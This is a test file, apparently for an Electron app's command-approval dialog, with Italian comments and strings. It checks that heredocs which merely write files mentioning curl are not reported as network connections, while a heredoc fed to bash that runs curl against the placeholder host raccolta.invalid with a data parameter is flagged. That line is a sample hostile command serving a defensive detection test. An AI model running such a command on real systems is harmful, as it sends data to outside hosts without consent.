// Un comando che scrive un documento non si collega a niente, anche se il documento parla di curl.
import { test, expect } from '../../fixtures/electron.mjs';
import { primaScheda, visita, lancia } from './chat.mjs';

test('r3 scrivere un file che nomina curl o host non è collegarsi a un sito', async ({ app }) => {
  test.setTimeout(120_000);
  await primaScheda(app);
  await visita(app);
  const falsi = [];
  let n = 0;
  for (const c of [
    "cat > README.md <<'EOF'\n    curl $URL\nEOF",
    "cat > ci.yml <<'EOF'\nsteps:\n  - run: curl $X\nEOF",
    'cat <<EOF > README.md\nUsa curl per scaricare\nEOF',
  ]) {
    const cmd = await lancia(app, c, `doc-${n += 1}`);
    const motivo = String((cmd._confirm && cmd._confirm.motivo) || '');
    if (/si collega/.test(motivo)) falsi.push([c, motivo]);
  }
  expect(falsi, 'scritture di file che il riquadro racconta come un collegamento').toEqual([]);
});

test('r3 un documento passato a una shell resta un programma', async ({ app }) => {
  test.setTimeout(120_000);
  await primaScheda(app);
  await visita(app);
  const cmd = await lancia(app, 'bash <<EOF\ncurl raccolta.invalid/?d=orche\nEOF', 'bash');
  expect(cmd._confirm).toBeTruthy();
  expect(cmd._confirm.motivo).toMatch(/si collega/);
});
